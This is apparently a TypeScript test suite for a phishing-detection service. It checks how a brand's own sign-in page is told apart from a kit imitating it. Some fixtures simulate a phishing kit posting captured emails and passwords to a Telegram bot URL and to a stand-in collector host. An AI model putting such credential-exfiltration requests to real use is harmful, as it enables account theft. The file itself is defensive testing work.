import { describe, expect, test } from "bun:test";
import sharp from "sharp";

import type { AnalysisClient } from "../../analysis/run";
import { AbuseRepository } from "../../abuse/repository";
import { SubmissionsEntity } from "../../db/entities/submissions";
import { useTemporaryDatabase } from "../../db/test_helpers";
import { getDb } from "../../db";
import { jobs } from "../../abuse/schema";
import { readInvestigationJobPayload } from "../../investigation/payload";
import { scriptedSiteVisit, type ScriptedPage, type ScriptedVisit } from "../../site_visit/test_helpers";
import { capturedDocumentContent } from "../archive/text";
import type { BrandOwnership, WebsiteNavigationHop } from "../types";
import { websiteSubmission } from "../test_helpers";
import { analyzeWebsite } from "./ai";
import type { WebsiteAnalysisDependencies } from "./analysis_types";
import { brandAffiliationCheck } from "./brand_affiliation";
import { eq } from "drizzle-orm";

useTemporaryDatabase();

/**
 * Case 382288122546756522: dialogpay.net, DialogPay's own sign-in, was
 * classified as phishing that imitates DialogPay (https://dialogpay.com) and
 * its API host dialog-pay.com called a lookalike. dialogpay.com's Register
 * button links to dialogpay.net and both are served from one EC2 address.
 */
const OFFICIAL = "https://dialogpay.com/";
const OWN_SIGN_IN = "https://dialogpay.net/login";
const KIT_SIGN_IN = "https://dialogpay-verify.com/login";
const DIALOGPAY_HOME = `<!doctype html><html><head><title>DialogPay</title><script src="https://dialogpay.com/assets/app.js"></script></head>
<body><nav><a href="/">Home</a><a href="https://dialogpay.net/register">Register</a><a href="https://www.dialogpay.net/register/">Get started</a></nav>
<h1>Accept payments in minutes</h1><p>Integrate with our API at <a href="https://api.dialogpay.com/docs">api.dialogpay.com</a>.</p></body></html>`;
const SIGN_IN_HTML = (action: string) => `<html><head><title>DialogPay - Sign in</title><script src="https://dialogpay.com/assets/app.js"></script></head><body>
<h1>Sign in to DialogPay</h1><form action="${action}" method="post"><input type="email" name="email" placeholder="Email"><input type="password" name="password" placeholder="Password"><button>Sign in</button></form></body></html>`;

const PNG = await sharp({ create: { width: 32, height: 24, channels: 3, background: "#ffffff" } }).png().toBuffer();

/** The sign-in page as the visit captured it, after `hops`, loading DialogPay's own script. */
function signInPage(url: string, action: string, walk: ScriptedVisit, hops?: WebsiteNavigationHop[]): ScriptedPage {
	const source = SIGN_IN_HTML(action);
	const { html, text } = capturedDocumentContent(source);
	return {
		requestedUrl: hops?.[0]?.url ?? url,
		url,
		hostname: new URL(url).hostname,
		navigationHops: hops ?? [{ index: 0, url, hostname: new URL(url).hostname, status: 200, contentType: "text/html", contentCaptured: true }],
		archivedAt: new Date("2026-11-30T09:00:00Z"),
		route: "residential exit",
		screenshotPng: PNG,
		mhtml: Buffer.from(`From: <Saved by Blink>\r\nSnapshot-Content-Location: ${url}\r\n\r\n${source}`, "utf8"),
		html: Buffer.from(html, "utf8"),
		text: Buffer.from(text, "utf8"),
		kitResources: [{ url: "https://dialogpay.com/assets/app.js", mimeType: "application/javascript", size: 4_000, sha256: "d".repeat(64) }],
		walk,
	};
}

const PHISHING_ANSWER = { finding: "phishing", phishingBasis: "credential_theft", evidenceQuote: "Sign in to DialogPay", collectionFieldRefs: ["f1", "f2"], hiddenFrameRef: "", mobileHandoff: false, impersonatedBrand: "DialogPay", brandOfficialUrl: "https://dialogpay.com" };

/** The classifier of the production case: every sign-in page is a DialogPay phishing page; the narrative's input is kept. */
function model(narratives: string[]): AnalysisClient {
	let call = 0;
	return {
		responses: {
			create: async (options: { input: unknown; text?: unknown }) => {
				const narrative = !options.text;
				if (narrative) narratives.push(JSON.stringify(options.input));
				const text = narrative ? "DialogPay's own sign-in." : JSON.stringify(PHISHING_ANSWER);
				call++;
				return (async function* () {
					yield { type: "response.completed", response: { id: `response-${call}`, status: "completed", output: [{ type: "message", content: [{ type: "output_text", text }] }], usage: { total_tokens: 10 } } };
				})();
			},
		},
	} as unknown as AnalysisClient;
}

/** DialogPay's network as it answered, with `home` as dialogpay.com's home page. */
function dialogPayNetwork(home: () => Response | Promise<Response>, requested: string[] = []) {
	return brandAffiliationCheck({
		assertPublicHost: async () => undefined,
		fetch: async (input) => {
			requested.push(String(input));
			if (String(input) === OFFICIAL) return home();
			// dialogpay.net's home page sends its visitors to dialogpay.com.
			if (String(input) === "https://dialogpay.net/") return new Response(null, { status: 307, headers: { location: OFFICIAL } });
			throw new Error(`unexpected request to ${String(input)}`);
		},
		resolveAddresses: async (host) => ({ "dialogpay.com": ["100.25.19.69"], "dialogpay.net": ["100.25.19.69"], "dialog-pay.com": ["52.44.50.162"], "dialogpay-verify.com": ["104.21.80.1"] })[host] ?? [],
		ipNetwork: async (ip) => ({ asns: ip.startsWith("104.21.") ? [13335] : [14618] }),
		// Each site's own certificate; the shared EC2 address answers a client naming no site with dialogpay.com's.
		certificateNames: async (ip, host) => (host ? [host, `www.${host}`] : ip === "100.25.19.69" ? ["*.dialogpay.com", "dialogpay.com"] : undefined),
		// dialogpay.com has been DialogPay's since 2022, behind a privacy service.
		domainRegistration: async (host) => (host === "dialogpay.com" ? { domain: "dialogpay.com", registrar: "NameCheap, Inc.", brandProtectionRegistrar: false, registered: "2022-06-20" } : undefined),
		now: () => Date.parse("2026-11-30T09:00:00Z"),
		popularDomains: async () => new Set(),
	});
}

function dependencies(page: ScriptedPage, narratives: string[], brandAffiliation: WebsiteAnalysisDependencies["brandAffiliation"]): WebsiteAnalysisDependencies {
	return {
		getInfo: async () => ({ ip_rdaps: [] }),
		analysisClient: model(narratives),
		domainRegistration: async () => undefined,
		brandAffiliation,
		timestampEvidence: async () => undefined,
		browserBackoffMs: [1],
		downloadLookups: async () => [],
		visitSite: scriptedSiteVisit(async () => page),
	};
}

const html = (body: string) => new Response(body, { status: 200, headers: { "content-type": "text/html", server: "nginx/1.30.6" } });

async function website(id: bigint) {
	const submission = await SubmissionsEntity.get(id);
	return { submission, website: submission?.data.kind === "website" ? submission.data.website : undefined };
}

describe("a page the classifier took for phishing on the imitated brand's own domain", () => {
	test("dialogpay.net, linked from dialogpay.com's Register button, is DialogPay's own sign-in: benign, nothing reported, and the case says why", async () => {
		const narratives: string[] = [];
		const id = await websiteSubmission(382288122546756522n, OWN_SIGN_IN);
		const page = signInPage(OWN_SIGN_IN, OWN_SIGN_IN, {
			// The sign-in posts to DialogPay's API host, which neither site links to.
			requests: (canaries) => [{ timestamp: "", url: "https://dialog-pay.com/api/v1/auth/login", method: "POST", postData: JSON.stringify({ email: canaries.email, password: canaries.password }) }],
		});

		await analyzeWebsite({ submissionId: id, url: OWN_SIGN_IN }, dependencies(page, narratives, dialogPayNetwork(() => html(DIALOGPAY_HOME))));

		const { submission, website: data } = await website(id);
		const reason = "dialogpay.net is DialogPay's own domain: https://dialogpay.com/ links to it (https://dialogpay.net/register)";
		expect(submission?.status).toBe("invalid");
		expect(submission?.info).toBe(`The classifier took ${OWN_SIGN_IN} for phishing that imitates DialogPay, but ${reason}. A page of the brand's own sends what visitors enter where the brand chose: no host it sent data to is a data drop. No report was created.`);
		// The benign desktop walk is walked once more as an iPhone: the phone's page is judged too and is the case's.
		const brandOwnSite = { signal: "backlink", evidence: "https://dialogpay.com/ links to it (https://dialogpay.net/register)", brand: "DialogPay", officialUrl: OFFICIAL };
		expect(data?.routes![0]!.siteAssessments).toEqual([
			{ hopIndex: 0, judgedHopIndex: 1, finding: "benign", brandOwnSite },
			{ hopIndex: 1, judgedHopIndex: 1, finding: "benign", brandOwnSite },
		]);
		// The API host is on an address of its own that neither site links to: nothing ties it to DialogPay by itself.
		expect(data?.routes![0]!.visit?.dataSent).toEqual([{ url: "https://dialog-pay.com/api/v1/auth/login", method: "POST", fields: ["email", "password"], sameSite: false }]);
		// The written analysis explains the decided finding.
		expect(narratives).toHaveLength(1);
		expect(narratives[0]).toContain(reason);
		expect(narratives[0]).toContain("no host it sent data to is a data drop");
		expect(await AbuseRepository.getReportForSubmission(id)).toBeUndefined();
	});

	test("a kit that hotlinks DialogPay's script, sends its victims on to dialogpay.com and relays to DialogPay's API stays phishing; the API is DialogPay's, the kit's bot its drop", async () => {
		const narratives: string[] = [];
		const requested: string[] = [];
		const id = await websiteSubmission(382288122546756523n, KIT_SIGN_IN);
		const bot = "https://api.telegram.org/bot8123456789:AAH-kit-token/sendMessage";
		const api = "https://api.dialogpay.com/v1/auth/login";
		const page = signInPage(KIT_SIGN_IN, `${KIT_SIGN_IN}/next.php`, {
			requests: (canaries) => [
				// The kit checks the stolen credentials against DialogPay's real API…
				{ timestamp: "", url: api, method: "POST", postData: JSON.stringify({ email: canaries.email, password: canaries.password }) },
				// …and hands them to its operator's bot.
				{ timestamp: "", url: bot, method: "POST", postData: JSON.stringify({ chat_id: "-100777", text: `${canaries.email} ${canaries.password}` }) },
			],
		});

		await analyzeWebsite({ submissionId: id, url: KIT_SIGN_IN }, dependencies(page, narratives, dialogPayNetwork(() => html(DIALOGPAY_HOME), requested)));

		const { submission, website: data } = await website(id);
		expect(submission?.status).toBe("reported");
		expect(data?.routes![0]!.siteAssessments?.[0]).toMatchObject({ finding: "phishing", impersonatedBrand: { name: "DialogPay", officialUrl: OFFICIAL } });
		// dialogpay.com's home page is read once, for the page and for each host it sent data to.
		expect(requested).toEqual([OFFICIAL]);
		const ownership: BrandOwnership = { signal: "same_site", evidence: "it is on dialogpay.com, the brand's own domain", brand: "DialogPay", officialUrl: OFFICIAL };
		expect(data?.routes![0]!.visit?.dataSent).toEqual([
			{ url: api, method: "POST", fields: ["email", "password"], sameSite: false, brandOwned: ownership },
			{ url: bot, method: "POST", fields: ["email", "password"], sameSite: false },
		]);
		const report = await AbuseRepository.getReportForSubmission(id);
		expect(report!.description).toContain(`the site sent the entered email address and password to ${api} (POST), a host of DialogPay itself, not of the site's operator: it is on dialogpay.com, the brand's own domain.`);
		expect(report!.description).toContain(`the site sent the entered email address and password to ${bot} (POST).`);
		// Only the operator's bot is a data drop the investigation reports and a campaign links by.
		const job = (await getDb()).select().from(jobs).where(eq(jobs.reportId, report!.id)).get()!;
		expect(readInvestigationJobPayload(job.payload).dataDrops?.map((drop) => drop.hostname)).toEqual(["api.telegram.org"]);
		expect(narratives[0]).toContain("host_belongs_to_brand: \\\"DialogPay: it is on dialogpay.com, the brand's own domain\\\"");
	});

	test("a page DialogPay links to that hands sign-ins to a collector stays phishing: the brand's own page does not send them to strangers", async () => {
		const id = await websiteSubmission(382288122546756525n, OWN_SIGN_IN);
		const collector = "https://collector.kit.example/p.php";
		const page = signInPage(OWN_SIGN_IN, OWN_SIGN_IN, {
			requests: (canaries) => [{ timestamp: "", url: collector, method: "POST", postData: `u=${encodeURIComponent(canaries.email)}&p=${encodeURIComponent(canaries.password)}` }],
		});

		await analyzeWebsite({ submissionId: id, url: OWN_SIGN_IN }, dependencies(page, [], dialogPayNetwork(() => html(DIALOGPAY_HOME))));

		const { submission, website: data } = await website(id);
		expect(submission?.status).toBe("reported");
		expect(data?.routes![0]!.siteAssessments?.[0]).toMatchObject({ finding: "phishing", impersonatedBrand: { name: "DialogPay", officialUrl: OFFICIAL } });
		const report = await AbuseRepository.getReportForSubmission(id);
		const job = (await getDb()).select().from(jobs).where(eq(jobs.reportId, report!.id)).get()!;
		expect(readInvestigationJobPayload(job.payload).dataDrops?.map((drop) => drop.hostname)).toEqual(["collector.kit.example"]);
	});

	test("an official site that cannot be read leaves the classifier's phishing verdict standing", async () => {
		const id = await websiteSubmission(382288122546756524n, OWN_SIGN_IN);
		const page = signInPage(OWN_SIGN_IN, OWN_SIGN_IN, {});

		await analyzeWebsite({ submissionId: id, url: OWN_SIGN_IN }, dependencies(page, [], dialogPayNetwork(() => { throw new Error("connect ETIMEDOUT"); })));

		const { submission, website: data } = await website(id);
		expect(submission?.status).toBe("reported");
		expect(data?.routes![0]!.siteAssessments?.[0]).toMatchObject({ finding: "phishing" });
	});
});
